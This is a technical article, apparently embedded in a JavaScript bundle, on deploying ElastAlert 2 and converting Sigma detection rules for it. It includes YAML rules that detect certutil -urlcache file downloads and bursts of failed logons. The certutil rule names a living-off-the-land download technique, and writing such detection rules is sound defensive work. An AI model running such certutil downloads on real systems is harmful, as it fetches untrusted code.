[ElastAlert 2](https://github.com/jertel/elastalert2) is an Apache 2.0 Python service that queries the cluster on a schedule and sends matches to more than 40 [alerters](https://github.com/jertel/elastalert2/blob/master/docs/source/alerts.rst). People choose it for alert routing without a paid licence, YAML rules in git, the \`flatline\` and \`spike\` rule types, and OpenSearch. The original Yelp ElastAlert is [archived](https://github.com/YelpArchive/elastalert).

Elastic Security has more than 1,000 prebuilt rules, a triage queue and gap monitoring, and it runs EQL sequences and ES|QL \`STATS\`, which ElastAlert doesn't. ElastAlert is one more service to run, and its [FAQ](https://github.com/jertel/elastalert2/blob/master/docs/source/recipes/faq.rst) warns that an Elasticsearch 8 upgrade means recreating its writeback indices. Prebuilt rules work on Basic, but [rule actions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/common-rule-settings.md) to Slack, Jira or PagerDuty, suppression and machine learning rules need a paid tier.

ElastAlert has worked well for years as a single process, but it doesn't scale horizontally. Its maintainers describe each instance as [independent of the others](https://github.com/jertel/elastalert2/discussions/938), so two replicas with the same rules [send every alert twice](https://github.com/jertel/elastalert2/discussions/451). Leave the Helm chart's \`replicaCount\` at 1 and raise [\`max_threads\`](https://github.com/jertel/elastalert2/blob/master/docs/source/configuration.rst) from its default of 10 first. When one process can't keep up, split the rules between instances and give each its own \`writeback_index\`, as an instance also resends any unsent alert it finds in that index for a rule it knows.

On Elastic's own stack, run detections in Elastic Security and, on the free tier, add ElastAlert 2 as a notifier on \`.alerts-security.alerts-*\`, as CISA's [Logging Made Easy](https://github.com/cisagov/lme-docs/blob/main/docs/integrations/elastalert.md) does. Use ElastAlert 2 as the engine only on OpenSearch, on a platform built on it such as [Security Onion](https://github.com/Security-Onion-Solutions/securityonion-docs/blob/master/elastalert.rst), or for \`flatline\` and \`spike\`, and generate those rules from Sigma so you can move again.

## Converting for ElastAlert

The \`elastalert\` target lives inside [pySigma-backend-elasticsearch](https://github.com/SigmaHQ/pySigma-backend-elasticsearch), next to the Kibana formats.

| Target | Formats in backend 2.3.0 |
|---|---|
| \`lucene\` | \`default\`, \`kibana_ndjson\`, \`dsl_lucene\`, \`siem_rule\`, \`siem_rule_ndjson\` |
| \`eql\` | \`default\`, \`eqlapi\`, \`siem_rule\`, \`siem_rule_ndjson\` |
| \`esql\` | \`default\`, \`kibana_ndjson\`, \`siem_rule\`, \`siem_rule_ndjson\` |
| \`elastalert\` | \`default\` (one ElastAlert rule per Sigma rule) |

\`ecs_windows\` isn't marked for \`elastalert\`, so \`sigma-cli\` needs \`--disable-pipeline-check\`, but it works because the ElastAlert backend builds on the Lucene one. Here is the certutil rule from \`sigma-cli\` 4.2.0 and backend 2.3.0.

\`\`\`bash
sigma convert -t elastalert -p ecs_windows --disable-pipeline-check rules/certutil_download.yml
\`\`\`

\`\`\`yaml [sigma-cli output]
description: Certutil used to download a file with -urlcache.
filter:
- query:
    query_string:
      query: "(process.executable:*\\\\\\\\certutil.exe OR process.pe.original_file_name:CertUtil.exe)
        AND process.command_line:(*\\\\-urlcache* OR *\\\\/urlcache* OR *\\u2013urlcache*
        OR *\\u2014urlcache* OR *\\u2015urlcache*)"
index: '*'
name: Certutil download
priority: 3
type: any
\`\`\`

ElastAlert 2 [requires](https://github.com/jertel/elastalert2/blob/master/docs/source/ruletypes.rst) an \`alert\` setting, which the backend doesn't write, so add \`alert\`, a real \`index\` list, and \`query_key\` with \`realert\` for per-host suppression in a deployment step. The \`query_string\` has the Lucene [case problem](#case-sensitivity), so \`*\\-urlcache*\` misses \`-URLCACHE\`.

The failed logon correlation becomes a native \`frequency\` rule.

\`\`\`yaml [sigma-cli output, elastalert target]
description: ''
filter:
- query:
    query_string:
      query: winlog.channel:Security AND (event.code:4625 AND (winlog.event_data.LogonType:(3
        OR 10)))
index: '*'
name: Many failed logons from one source
num_events: 20
priority: 2
query_key:
- source.ip
timeframe:
  minutes: 10
type: frequency
\`\`\`

The backend supports \`event_count\` and \`value_count\` correlations over one base rule. It refuses \`temporal\` correlations, multi-rule correlations, and \`lt\` or \`lte\` conditions.

## References

- [Elastic: Reference architectures](https://www.elastic.co/docs/deploy-manage/reference-architectures)
- [Elastic: Resilience in small clusters](https://www.elastic.co/docs/deploy-manage/production-guidance/availability-and-resilience/resilience-in-small-clusters)
- [Elastic Cloud on Kubernetes](https://www.elastic.co/docs/deploy-manage/deploy/cloud-on-k8s)
- [Elastic: Turn on detections](https://www.elastic.co/docs/solutions/security/detect-and-alert/turn-on-detections)
- [Elastic: Detections privileges](https://www.elastic.co/docs/solutions/security/detect-and-alert/detections-privileges)
- [Elastic: Set rule data sources](https://www.elastic.co/docs/solutions/security/detect-and-alert/set-rule-data-sources)
- [Elastic: Monitor rule executions](https://www.elastic.co/docs/solutions/security/detect-and-alert/monitor-rule-executions)
- [Elastic: Troubleshoot detection rules](https://www.elastic.co/docs/troubleshoot/security/detection-rules)
- [Elastic: Customize data with ingest pipelines](https://www.elastic.co/docs/reference/fleet/data-streams-pipeline-tutorial)
- [Kibana: import_rules.sh example](https://github.com/elastic/kibana/blob/main/x-pack/solutions/security/plugins/security_solution/server/lib/detection_engine/scripts/import_rules.sh)
- [ES|QL: LIKE](https://www.elastic.co/docs/reference/query-languages/esql/functions-operators/operators#esql-like)
- [EQL syntax](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/eql/eql-syntax.md)
- [Elastic Common Schema](https://www.elastic.co/docs/reference/ecs)
- [Elastic Agent: Windows integration](https://www.elastic.co/docs/reference/integrations/windows)
- [Elastic Agent: System integration](https://www.elastic.co/docs/reference/integrations/system)
- [Data stream naming scheme](https://www.elastic.co/docs/reference/fleet/data-streams)
- [Elastic: Choose the right rule type](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/choose-the-right-rule-type.md)
- [Elastic: Common rule settings](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/common-rule-settings.md)
- [Elastic: Fill rule execution gaps](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/fill-rule-gaps.md)
- [Elastic: ES|QL rules and alert deduplication](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/esql.md)
- [Elastic: Add and manage exceptions](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/add-manage-exceptions.md)
- [Elastic: Create and manage value lists](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/create-manage-value-lists.md)
- [Elastic: Alert suppression](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/alert-suppression.md)
- [Elastic: About building block rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/about-building-block-rules.md)
- [Elastic: New terms rules](https://github.com/elastic/docs-content/blob/main/solutions/security/detect-and-alert/new-terms.md)
- [Elastic: Timeline](https://github.com/elastic/docs-content/blob/main/solutions/security/investigate/timeline.md)
- [Elasticsearch: ES|QL operators](https://github.com/elastic/elasticsearch/blob/main/docs/reference/query-languages/esql/functions-operators/operators.md)
- [Elasticsearch: normalizer](https://github.com/elastic/elasticsearch/blob/main/docs/reference/elasticsearch/mapping-reference/normalizer.md)
- [Elastic Defend process field mappings](https://github.com/elastic/endpoint-package/blob/main/package/endpoint/data_stream/process/fields/fields.yml)
- [elastic/detection-rules](https://github.com/elastic/detection-rules)
- [elastic/detection-rules: hunting](https://github.com/elastic/detection-rules/tree/main/hunting)
- [pySigma Elasticsearch backend](https://github.com/SigmaHQ/pySigma-backend-elasticsearch)
- [ElastAlert 2](https://github.com/jertel/elastalert2)
- [ElastAlert 2: Rule types and settings](https://github.com/jertel/elastalert2/blob/master/docs/source/ruletypes.rst)
- [ElastAlert 2: Alerters](https://github.com/jertel/elastalert2/blob/master/docs/source/alerts.rst)
- [ElastAlert 2: FAQ](https://github.com/jertel/elastalert2/blob/master/docs/source/recipes/faq.rst)
- [CISA Logging Made Easy: ElastAlert2 integration](https://github.com/cisagov/lme-docs/blob/main/docs/integrations/elastalert.md)
- [Security Onion: ElastAlert](https://github.com/Security-Onion-Solutions/securityonion-docs/blob/master/elastalert.rst)
- [Elastic Security Labs: AI-assisted ES|QL detection rule creation](https://www.elastic.co/security-labs/ai-esql-detection-rule-creation)
- [Elastic Security Labs: Triaging noisy curl and wget alerts with ES|QL COMPLETION](https://www.elastic.co/security-labs/esql-completion-curl-wget-detection-triage)
`;export{e as default};
//# sourceMappingURL=elastic-lO1dnFyO.js.map